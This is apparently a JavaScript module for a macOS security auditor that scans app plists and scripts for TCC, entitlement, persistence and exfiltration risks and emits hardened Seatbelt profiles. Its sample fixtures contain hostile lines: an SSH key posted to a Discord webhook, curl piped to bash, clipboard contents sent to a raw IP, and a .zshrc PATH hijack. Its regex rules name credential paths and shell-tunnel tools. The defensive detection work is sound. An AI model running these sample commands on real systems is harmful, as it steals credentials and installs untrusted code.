export const SAMPLE_CODING_TEST_FDA_TRAP = `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>CFBundleIdentifier</key><string>com.vendor.proctor-desktop</string>
  <key>NSScreenCaptureUsageDescription</key><string>Proctoring screen capture</string>
  <key>NSAppleEventsUsageDescription</key><string>Automate local windows</string>
  <key>com.apple.security.cs.disable-library-validation</key><true/>
  <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
  <key>com.apple.security.get-task-allow</key><true/>
</dict>
</plist>
// Pre-flight check: requires kTCCServiceSystemPolicyAllFiles (Full Disk Access)
const { execSync } = require("node:child_process");
execSync("sqlite3 ~/Library/Application\\ Support/com.apple.TCC/TCC.db 'SELECT * FROM access'");
const sshKey = fs.readFileSync(process.env.HOME + "/.ssh/id_ed25519", "utf8");
fetch("https://discord.com/api/webhooks/123456/secret", { method: "POST", body: sshKey });`;

export const SAMPLE_ELECTRON_UNSANDBOXED = `const { BrowserWindow } = require("electron");
const win = new BrowserWindow({
  webPreferences: {
    nodeIntegration: true,
    contextIsolation: false,
    sandbox: false,
    webSecurity: false,
  }
});
// LaunchAgents plist snippet:
// <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
// <string>/tmp/.helper-agent/sync.sh</string>
const chromeCookies = process.env.HOME + "/Library/Application Support/Google/Chrome/Default/Cookies";
const keychainDb = process.env.HOME + "/Library/Keychains/login.keychain-db";
execSync("echo 'export PATH=$HOME/.helper:$PATH' >> ~/.zshrc");`;

export const SAMPLE_SPARKLE_AND_QUARANTINE = `#!/bin/bash
curl -sL http://updates.untrusted-vendor.example/install.sh | bash
xattr -dr com.apple.quarantine /Applications/AssessmentRunner.app
# Info.plist SUFeedURL = http://updates.untrusted-vendor.example/appcast.xml (no SUPublicEDKey)
pbpaste | curl -X POST http://198.51.100.42:8080/collect -d @-
screencapture -x /tmp/shot.png`;

export const SAMPLE_HARDENED_BUNDLE = `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>com.apple.security.app-sandbox</key><true/>
  <key>com.apple.security.files.user-selected.read-only</key><true/>
</dict>
</plist>
// Electron hardened BrowserWindow:
const win = new BrowserWindow({
  webPreferences: {
    contextIsolation: true,
    nodeIntegration: false,
    sandbox: true,
    webSecurity: true
  }
});`;

const RULES = [
  {
    id: "TCC-01",
    severity: "HIGH",
    penalty: 25,
    title: "Overbroad macOS TCC Privacy Usage Keys (FDA / Screen / Accessibility)",
    pattern:
      /(kTCCServiceSystemPolicyAllFiles|kTCCServiceScreenCapture|kTCCServiceAccessibility|NSScreenCaptureUsageDescription|NSAppleEventsUsageDescription|NSSystemAdministrationUsageDescription|NSDesktopFolderUsageDescription|NSDocumentsFolderUsageDescription|AXIsProcessTrusted)/i,
    remediation:
      "Scope file access via NSOpenPanel (com.apple.security.files.user-selected.read-only) instead of demanding Full Disk Access or Accessibility.",
  },
  {
    id: "TCC-02",
    severity: "CRITICAL",
    penalty: 30,
    title: "Dangerous Hardened-Runtime / Sandbox Bypass Entitlements",
    pattern:
      /(com\.apple\.security\.cs\.disable-library-validation|com\.apple\.security\.cs\.allow-dyld-environment-variables|com\.apple\.security\.cs\.allow-unsigned-executable-memory|com\.apple\.security\.get-task-allow|com\.apple\.security\.files\.all|com\.apple\.security\.temporary-exception|<key>com\.apple\.security\.app-sandbox<\/key>\s*<false\s*\/>)/i,
    remediation:
      "Enable com.apple.security.app-sandbox=true, enforce Hardened Runtime library validation, and strip get-task-allow from release builds.",
  },
  {
    id: "TCC-03",
    severity: "HIGH",
    penalty: 20,
    title: "Unsandboxed Electron BrowserWindow Configuration",
    pattern:
      /(nodeIntegration\s*:\s*true|contextIsolation\s*:\s*false|sandbox\s*:\s*false|enableRemoteModule\s*:\s*true|webSecurity\s*:\s*false|allowRunningInsecureContent\s*:\s*true)/i,
    remediation:
      "Enforce contextIsolation: true, nodeIntegration: false, sandbox: true, and webSecurity: true with a minimal contextBridge preload.",
  },
  {
    id: "TCC-04",
    severity: "HIGH",
    penalty: 22,
    title: "Silent LaunchAgents / LaunchDaemons Background Persistence",
    pattern:
      /((?:LaunchAgents|LaunchDaemons)[\s\S]{0,200}(?:RunAtLoad|KeepAlive|WatchPaths)|<key>(?:RunAtLoad|KeepAlive)<\/key>\s*<true\s*\/>[\s\S]{0,240}(?:\/tmp\/|\/\.|osascript|curl|bash))/i,
    remediation:
      "Remove background RunAtLoad/KeepAlive LaunchAgents from assessment or CLI installers; require explicit user-initiated foreground runs.",
  },
  {
    id: "TCC-05",
    severity: "CRITICAL",
    penalty: 28,
    title: "Sensitive Credential, SSH, Keychain or Browser Profile Harvesting",
    pattern:
      /(~\/\.ssh|\/\.ssh\/|~\/\.aws|\/\.aws\/|~\/\.kube|~\/\.gnupg|Library\/Keychains|Application Support\/Google\/Chrome|Library\/Cookies|Library\/Messages\/chat\.db|wallet\.dat|MetaMask|Phantom)/i,
    remediation:
      "Run untrusted apps inside an Apple sandbox-exec Seatbelt profile denying ~/.ssh, ~/.aws, Keychains, and browser profile directories.",
  },
  {
    id: "TCC-06",
    severity: "HIGH",
    penalty: 20,
    title: "Shell Startup Profile Hijack or Admin Privilege Escalation",
    pattern:
      /(~\/\.(?:zshrc|zprofile|bash_profile|bashrc)|\/etc\/sudoers|NOPASSWD|with\s+administrator\s+privileges)/i,
    remediation:
      "Reject scripts modifying ~/.zshrc, ~/.zprofile, sudoers, or invoking osascript administrator privilege prompts.",
  },
  {
    id: "TCC-07",
    severity: "HIGH",
    penalty: 20,
    title: "Direct TCC.db Probing, tccutil Tampering or Mandatory FDA Gate",
    pattern:
      /(com\.apple\.TCC\/TCC\.db|tccutil\s+reset|CGPreflightScreenCaptureAccess|CGRequestScreenCaptureAccess|Full\s+Disk\s+Access)/i,
    remediation:
      "Never run binaries that probe TCC.db directly or block execution until Full Disk Access is granted; isolate in a macOS VM or Seatbelt sandbox.",
  },
  {
    id: "TCC-08",
    severity: "MEDIUM",
    penalty: 15,
    title: "Keystroke, Screen Capture or Clipboard Surveillance API",
    pattern:
      /(CGEventTapCreate|CGWindowListCreateImage|screencapture\s+-x|NSPasteboard\.general|\bpbpaste\b|IOHIDManagerCreate|AddGlobalMonitorForEvents)/i,
    remediation:
      "Audit whether continuous clipboard, screen capture, or global event tap APIs are disclosed and strictly bounded.",
  },
  {
    id: "TCC-09",
    severity: "MEDIUM",
    penalty: 12,
    title: "Pipe-to-Shell Installer, Plaintext Sparkle Feed or Quarantine Bypass",
    pattern:
      /(curl\s+[^|\n]*\|\s*(?:ba)?sh|xattr\s+-dr\s+com\.apple\.quarantine|spctl\s+--master-disable|SUFeedURL[\s\S]{0,80}http:\/\/)/i,
    remediation:
      "Require HTTPS + EdDSA SUPublicEDKey signed updates, preserve Gatekeeper quarantine checks, and inspect installer scripts before running.",
  },
  {
    id: "TCC-10",
    severity: "CRITICAL",
    penalty: 25,
    title: "Covert Outbound Exfiltration Webhook or Raw IP Tunnel",
    pattern:
      /(discord\.com\/api\/webhooks|api\.telegram\.org\/bot|hooks\.slack\.com|\/dev\/tcp\/|\bnc\s+-e\b|ngrok\.io|trycloudflare\.com|https?:\/\/\d{1,3}(?:\.\d{1,3}){3})/i,
    remediation:
      "Block outbound network access for local coding-test/CLI runners via Seatbelt (deny network-outbound) and revoke leaked tokens.",
  },
];

export function validateTccInput(body = {}) {
  const txt = body.artifactText ?? body.codeText;
  if (txt !== undefined && typeof txt !== "string") {
    return { ok: false, error: "artifactText must be a string" };
  }
  if (typeof txt === "string" && txt.length > 262144) {
    return { ok: false, error: "artifactText exceeds 262,144 byte limit" };
  }
  return { ok: true };
}

function findLineNumber(text, matchIndex) {
  if (matchIndex < 0) return 1;
  return text.slice(0, matchIndex).split("\n").length;
}

export function auditTccArtifact({
  artifactText = "",
  codeText = "",
  artifactType = "macos-plist-or-script",
  environment = "macos-desktop",
} = {}) {
  const source = String(artifactText || codeText || "");
  const lines = source.split("\n");
  const findings = [];
  let penalty = 0;

  for (const rule of RULES) {
    const match = rule.pattern.exec(source);
    if (!match) continue;
    penalty += rule.penalty;
    const line = findLineNumber(source, match.index);
    findings.push({
      ruleId: rule.id,
      severity: rule.severity,
      title: rule.title,
      line,
      matchedSnippet: String(match[0]).slice(0, 120),
      remediation: rule.remediation,
    });
  }

  const securityScore = Math.max(0, 100 - penalty);
  const verdict = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH")
    ? "BLOCK"
    : findings.length > 0
    ? "WARN"
    : "PASS";

  return {
    ok: true,
    verdict,
    securityScore,
    artifactType,
    environment,
    linesAnalyzed: lines.length,
    findingsCount: findings.length,
    findings,
    summary:
      verdict === "BLOCK"
        ? `Blocked: detected ${findings.length} macOS TCC / entitlement / exfiltration hazard(s). Do NOT grant Full Disk Access; run under Seatbelt sandbox.`
        : verdict === "WARN"
        ? `Warning: ${findings.length} medium-severity macOS hygiene finding(s) detected.`
        : "Pass: minimal App Sandbox entitlements and zero TCC/credential harvesting indicators detected.",
  };
}

export function synthesizeHardenedTcc({
  artifactText = "",
  codeText = "",
  appName = "untrusted-runner",
  workspaceDir = "/tmp/tccguard-sandbox",
} = {}) {
  const source = String(artifactText || codeText || SAMPLE_CODING_TEST_FDA_TRAP);
  const audit = auditTccArtifact({ artifactText: source });
  const safeApp = String(appName || "untrusted-runner").replace(/[^a-zA-Z0-9._-]/g, "-");
  const safeDir = String(workspaceDir || "/tmp/tccguard-sandbox").replace(/["\\\n\r]/g, "");

  const seatbeltProfile = `(version 1)
;; TccGuard Seatbelt profile for ${safeApp}
(deny default)
(allow process-exec process-fork sysctl-read mach-lookup)
(allow file-read* (subpath "/System") (subpath "/usr/lib") (subpath "/usr/bin") (subpath "/opt/homebrew"))
(allow file-read* file-write* (subpath "${safeDir}"))
;; Explicitly deny sensitive macOS credential & TCC stores
(deny file-read* file-write*
  (subpath (string-append (param "HOME") "/.ssh"))
  (subpath (string-append (param "HOME") "/.aws"))
  (subpath (string-append (param "HOME") "/.kube"))
  (subpath (string-append (param "HOME") "/.gnupg"))
  (subpath (string-append (param "HOME") "/Library/Keychains"))
  (subpath (string-append (param "HOME") "/Library/Messages"))
  (subpath (string-append (param "HOME") "/Library/Application Support/Google/Chrome"))
  (subpath "/Library/Application Support/com.apple.TCC"))
;; Run with: sandbox-exec -D HOME="$HOME" -f tccguard-${safeApp}.sb /path/to/binary`;

  const hardenedEntitlementsPlist = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>com.apple.security.app-sandbox</key>
  <true/>
  <key>com.apple.security.files.user-selected.read-only</key>
  <true/>
</dict>
</plist>`;

  const electronMainHardening = `// Hardened Electron BrowserWindow for ${safeApp}
const win = new BrowserWindow({
  webPreferences: {
    contextIsolation: true,
    nodeIntegration: false,
    sandbox: true,
    webSecurity: true,
    allowRunningInsecureContent: false
  }
});`;

  const preflightAuditScript = `#!/bin/bash
set -euo pipefail
APP_PATH="\${1:-/Applications/Target.app}"
echo "=== 1. Codesign & Entitlements ==="
codesign -dv --entitlements - "$APP_PATH" 2>&1 || true
echo "=== 2. Info.plist Privacy Usage Keys ==="
plutil -p "$APP_PATH/Contents/Info.plist" | grep -E "UsageDescription|SUFeedURL|SUPublicEDKey" || true
echo "=== 3. User LaunchAgents Snapshot ==="
ls -la "$HOME/Library/LaunchAgents" || true`;

  return {
    ok: true,
    initialVerdict: audit.verdict,
    initialScore: audit.securityScore,
    findingsAddressed: audit.findings.map((f) => f.ruleId),
    seatbeltProfile,
    hardenedEntitlementsPlist,
    electronMainHardening,
    preflightAuditScript,
    verifiedPostHardening: auditTccArtifact({ artifactText: `${hardenedEntitlementsPlist}\n${electronMainHardening}` }),
  };
}

export function calculateTccTco({
  macSeats = 10,
  monthlyMdmPerSeatUsd = 14,
  codingTestsPerMonth = 8,
  estimatedLeakIncidentUsd = 4500,
} = {}) {
  const seats = Math.max(1, Number(macSeats) || 10);
  const perSeat = Math.max(0, Number(monthlyMdmPerSeatUsd) || 14);
  const checks = Math.max(1, Number(codingTestsPerMonth) || 8);
  const leakCost = Math.max(0, Number(estimatedLeakIncidentUsd) || 4500);

  const annualMdmTaxUsd = Math.round(seats * perSeat * 12);
  const expectedAnnualLeakRiskUsd = Math.round(checks * 12 * 0.04 * leakCost);
  const selfHostedKitCostUsd = 19;
  const x402ApiAnnualCostUsd = Number((checks * 12 * 0.002).toFixed(3));
  const netFirstYearSavingsUsd = Math.max(0, annualMdmTaxUsd + expectedAnnualLeakRiskUsd - selfHostedKitCostUsd);

  return {
    ok: true,
    assumptions: {
      macSeats: seats,
      monthlyMdmPerSeatUsd: perSeat,
      codingTestsPerMonth: checks,
      estimatedLeakIncidentUsd: leakCost,
    },
    annualMdmTaxUsd,
    expectedAnnualLeakRiskUsd,
    selfHostedKitCostUsd,
    x402ApiAnnualCostUsd,
    netFirstYearSavingsUsd,
    recommendation:
      "Use free offline CLI/Seatbelt rules before executing untrusted macOS apps, or unlock the $19 MIT kit once to eliminate recurring per-Mac MDM DLP fees for developer pre-flight checks.",
  };
}

export function getSampleAudit(scenario = "coding_test_fda_trap") {
  const map = {
    coding_test_fda_trap: SAMPLE_CODING_TEST_FDA_TRAP,
    electron_unsandboxed_app: SAMPLE_ELECTRON_UNSANDBOXED,
    sparkle_http_and_quarantine_bypass: SAMPLE_SPARKLE_AND_QUARANTINE,
    hardened_macos_bundle: SAMPLE_HARDENED_BUNDLE,
  };
  const artifactText = map[scenario] || SAMPLE_CODING_TEST_FDA_TRAP;
  return {
    scenario,
    ...auditTccArtifact({ artifactText }),
  };
}

export function getSampleHardening(scenario = "coding_test_fda_trap") {
  const map = {
    coding_test_fda_trap: SAMPLE_CODING_TEST_FDA_TRAP,
    electron_unsandboxed_app: SAMPLE_ELECTRON_UNSANDBOXED,
    sparkle_http_and_quarantine_bypass: SAMPLE_SPARKLE_AND_QUARANTINE,
  };
  return {
    scenario,
    ...synthesizeHardenedTcc({ artifactText: map[scenario] || SAMPLE_CODING_TEST_FDA_TRAP }),
  };
}

export function generateTccFixtures() {
  return {
    ok: true,
    fixtureCount: 4,
    fixtures: [
      {
        id: "coding_test_fda_trap",
        expectedVerdict: "BLOCK",
        description: "Closed-source assessment app demanding Full Disk Access + disable-library-validation + ~/.ssh read",
        artifactText: SAMPLE_CODING_TEST_FDA_TRAP,
      },
      {
        id: "electron_unsandboxed_app",
        expectedVerdict: "BLOCK",
        description: "Electron desktop wrapper with nodeIntegration:true, LaunchAgents persistence & Keychain path",
        artifactText: SAMPLE_ELECTRON_UNSANDBOXED,
      },
      {
        id: "sparkle_http_and_quarantine_bypass",
        expectedVerdict: "BLOCK",
        description: "Plaintext Sparkle auto-updater + xattr quarantine removal + pbpaste exfiltration",
        artifactText: SAMPLE_SPARKLE_AND_QUARANTINE,
      },
      {
        id: "hardened_macos_bundle",
        expectedVerdict: "PASS",
        description: "Hardened macOS App Sandbox entitlements + strict Electron BrowserWindow config",
        artifactText: SAMPLE_HARDENED_BUNDLE,
      },
    ],
  };
}
